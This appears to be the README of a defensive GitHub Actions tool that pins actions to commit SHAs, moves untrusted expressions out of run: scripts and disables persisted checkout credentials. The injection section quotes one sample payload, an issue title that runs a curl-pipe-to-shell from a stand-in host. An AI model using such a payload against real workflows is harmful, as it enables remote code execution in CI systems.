# workflow-autofix

**Finds *and* fixes three common GitHub Actions security problems: unpinned actions, script injection, and checkout credentials left on disk.** Use it as a **GitHub Action**, a **pre-commit hook**, or a **CLI**. Standard library only, no dependencies.

**Used by:** [cnpm/cnpmcore](https://github.com/cnpm/cnpmcore) ([cnpm/cnpmcore#1227](https://github.com/cnpm/cnpmcore/pull/1227), merged Dec 8, 2026)

**The GitHub Action never changes your files or your CI.** It accepts only `check` and `diff`: it never writes files, commits, pushes or opens pull requests. `fix` exists only in the local CLI and the opt-in `workflow-autofix-fix` pre-commit hook, which you run yourself.

Report-only scanners tell you what's wrong. workflow-autofix also writes the exact fix, and leaves anything it can't fix safely for you to review.

## Quick start (GitHub Action)

Copy this into `.github/workflows/workflow-autofix.yml`:

```yaml
name: workflow-autofix
on: [push, pull_request]

permissions:
  contents: read

jobs:
  workflow-autofix:
    runs-on: ubuntu-latest
    steps:
      - uses: actions/checkout@v5
        with:
          persist-credentials: false
      - uses: fitzyracing1/workflow-autofix@v0.1.0
```

To pin this action to a commit SHA, use this line instead:

```yaml
      - uses: fitzyracing1/workflow-autofix@6758d7b1b36c1d39e8bbb98ac8e253fb427cc786 # v0.1.0
```

With the defaults the step reports findings as annotations and fails if there are any. Set `fail-on: never` to report without failing. Nothing in your repository or workflows is modified.

## Install and use

### 1. GitHub Action: options

Start from the [quick start](#quick-start-github-action) above. To show the suggested patch in the job summary (nothing is written), pick checks, or report without failing:

```yaml
      - uses: fitzyracing1/workflow-autofix@v0.1.0
        with:
          mode: diff                          # check (default) | diff
          path: .github/workflows
          checks: pin,injection,credentials   # any comma list (default: all)
          fail-on: never                      # findings (default) | never
          sponsor-note: true                  # one quiet line at the end of the job summary
```

| Input | Default | What it does |
|---|---|---|
| `mode` | `check` | `check` reports findings as annotations. `diff` also shows the suggested patch in the job summary. `fix` is rejected with an error: the action never changes your files. |
| `path` | `.github/workflows` | Repo root, a workflows directory, or one workflow file |
| `checks` | `pin,injection,credentials` | Which checks to run |
| `fail-on` | `findings` | `findings` fails the step when there are findings. `never` only reports (annotations become warnings). |
| `sponsor-note` | `true` | Adds one quiet sponsor line at the end of the job summary. It never appears in annotations or CLI output and never affects the result. |

| Output | What it is |
|---|---|
| `findings` | Number of findings |
| `fixable` | Findings with an automatic fix (`diff` mode; `check` mode never resolves SHAs, so it's 0 there) |
| `result` | `pass` or `findings` |

In `diff` mode the action resolves tags to commit SHAs with the job's read-only `github.token`.

### 2. pre-commit

```yaml
# .pre-commit-config.yaml
repos:
  - repo: https://github.com/fitzyracing1/workflow-autofix
    rev: v0.1.0
    hooks:
      - id: workflow-autofix        # check; fails on findings
      # - id: workflow-autofix-fix  # opt-in: applies the safe fixes to your local files
```

```sh
pre-commit install
```

The fix hook changes your local files and then fails, so you review the change with `git diff` before committing.

### 3. CLI (pipx, no clone)

```sh
pipx run --spec git+https://github.com/fitzyracing1/workflow-autofix@v0.1.0 workflow-autofix check
pipx run --spec git+https://github.com/fitzyracing1/workflow-autofix@v0.1.0 workflow-autofix diff
pipx run --spec git+https://github.com/fitzyracing1/workflow-autofix@v0.1.0 workflow-autofix fix --checks pin,credentials
```

| Command | What it does |
|---|---|
| `check` | Report findings. Exit 1 on findings. Offline: never calls the network. `--json`, `--github` (annotations), `--warn-only`. |
| `diff` | Print the safe fixes as a unified diff. Writes nothing. Findings it won't fix are listed on stderr with the reason. |
| `fix` | Write those fixes to local files. Review with `git diff`. |
| `--checks` | Comma list of `pin`, `injection`, `credentials` (default: all) |
| `--offline` / `--sha-map FILE` | Don't call the GitHub API; optionally resolve tags from a JSON map `{"owner/repo@tag": "<sha>"}` |

The CLI and hooks never commit, push or open pull requests. SHA lookups use `gh api` when `gh` is installed (your login, better rate limits) and fall back to unauthenticated HTTPS.

## What each check finds and fixes

### `pin`: actions on a tag or branch instead of a commit

A tag like `@v4` can be moved to different code at any time. Pinning to the full commit SHA makes the workflow run exactly the code you reviewed.

```yaml
# before
      - uses: actions/checkout@v4
# after
      - uses: actions/checkout@11bd71901bbe5b1630ceea73d27597364c9af683 # v4
```

- Resolves the tag through the GitHub API (annotated tags are followed to their commit) and keeps the tag as a trailing comment, so Dependabot and Renovate keep updating it.
- Covers step actions, sub-path actions (`github/codeql-action/init@v3`) and reusable workflows (`owner/repo/.github/workflows/x.yml@v1`).
- Skips local actions (`./...`), `docker://` images and refs that are already SHAs.
- **Reported, not rewritten:** branch refs (`@main`, `@master`, a `v3` branch), unknown refs, or when the API can't be reached. Pinning a branch would freeze code that's meant to move, so it's your call.

### `injection`: untrusted input pasted into a `run:` script

`${{ github.event.issue.title }}` is pasted into the script text before the shell runs, so a title like `"; curl evil.sh | sh #` runs as code. Passing it through an environment variable makes the shell treat it as data.

```yaml
# before
      - run: |
          echo "New issue: ${{ github.event.issue.title }}"
          git log -1 origin/${{ github.head_ref }}
# after
      - run: |
          echo "New issue: ${ISSUE_TITLE}"
          git log -1 origin/"${HEAD_REF}"
        env:
          ISSUE_TITLE: ${{ github.event.issue.title }}
          HEAD_REF: ${{ github.head_ref }}
```

- Flags attacker-controllable fields: issue, PR and discussion titles and bodies, comment and review bodies, `github.head_ref`, PR head ref/label, commit messages and author names/emails, `workflow_run` branch and commit fields, wiki page names. Safe values like `github.sha` or `pull_request.number` are ignored.
- Inside double quotes it writes `${VAR}`; unquoted it writes `"${VAR}"`. It adds to an existing step `env:` (reusing a variable that already holds the same expression) and picks names that don't clash with anything in the file.
- **Reported, not rewritten:** single quotes, heredocs, backticks, `$(( ))`, expressions with functions or operators (`toJSON(...)`, `a || b`), a quoted one-line `run:`, non-bash shells (`pwsh`, `python`, `cmd`), Windows runners, and `runs-on` expressions that could be Windows.

### `credentials`: `actions/checkout` leaving the token in `.git/config`

By default checkout writes the job's token into `.git/config`, where every later step (and anything uploaded as an artifact) can read it.

```yaml
# before
      - uses: actions/checkout@08c6903cd8c0fde910a37f88322edcfb5dd907a8 # v5
# after
      - uses: actions/checkout@08c6903cd8c0fde910a37f88322edcfb5dd907a8 # v5
        with:
          persist-credentials: false
```

- Adds the key to an existing `with:` block (keeping its comments) or creates one.
- **Reported, not rewritten:** jobs where a later step pushes, commits, fetches or otherwise uses git credentials (`git push`, `git commit`, `git fetch`, auto-commit actions, `peter-evans/create-pull-request`, `changesets/action`, semantic-release, gh-pages deploys, local `./` actions it can't see into). Set `persist-credentials: true` explicitly if the job needs it; an explicit value is respected and never reported.

## How fixes stay safe

- Edits are text-based, so comments, quoting and key order are kept. Running `fix` twice changes nothing the second time.
- Anything uncertain is reported with the reason, never rewritten.
- Tested on real workflows from cnpmcore, moveit2, prometheus-operator, adapttable and nightshift: after `fix`, every workflow parses to the same structure apart from the intended changes, and no existing line is removed (`tests/fixtures/regression/`).

## Works alongside harden-permissions and zizmor

workflow-autofix is a sibling of [harden-permissions](https://github.com/fitzyracing1/harden-permissions), which adds least-privilege `permissions:` blocks; run both for full coverage. It also sits happily next to [zizmor](https://github.com/zizmorcore/zizmor) and CodeQL: those audit more rules, and workflow-autofix writes the fix for the three problems people hit most.

## Sponsor

workflow-autofix is free and open source, and stays that way. If it saves you time, sponsor it on [GitHub Sponsors](https://github.com/sponsors/fitzyracing1) to keep it maintained:

- [**$5/month Backer**](https://github.com/sponsors/fitzyracing1)
- [**$15/month Insider**](https://github.com/sponsors/fitzyracing1)
- [**$25 one-time**](https://github.com/sponsors/fitzyracing1)
- [**$49/month lit-fixer Pro**](https://github.com/sponsors/fitzyracing1)
- [**$100/month Team**](https://github.com/sponsors/fitzyracing1)
- [**$199/month lit-fixer Team**](https://github.com/sponsors/fitzyracing1)
- [**$400/month Guardrail Partner**](https://github.com/sponsors/fitzyracing1)

## License

MIT © 2026 Joshua Almeida
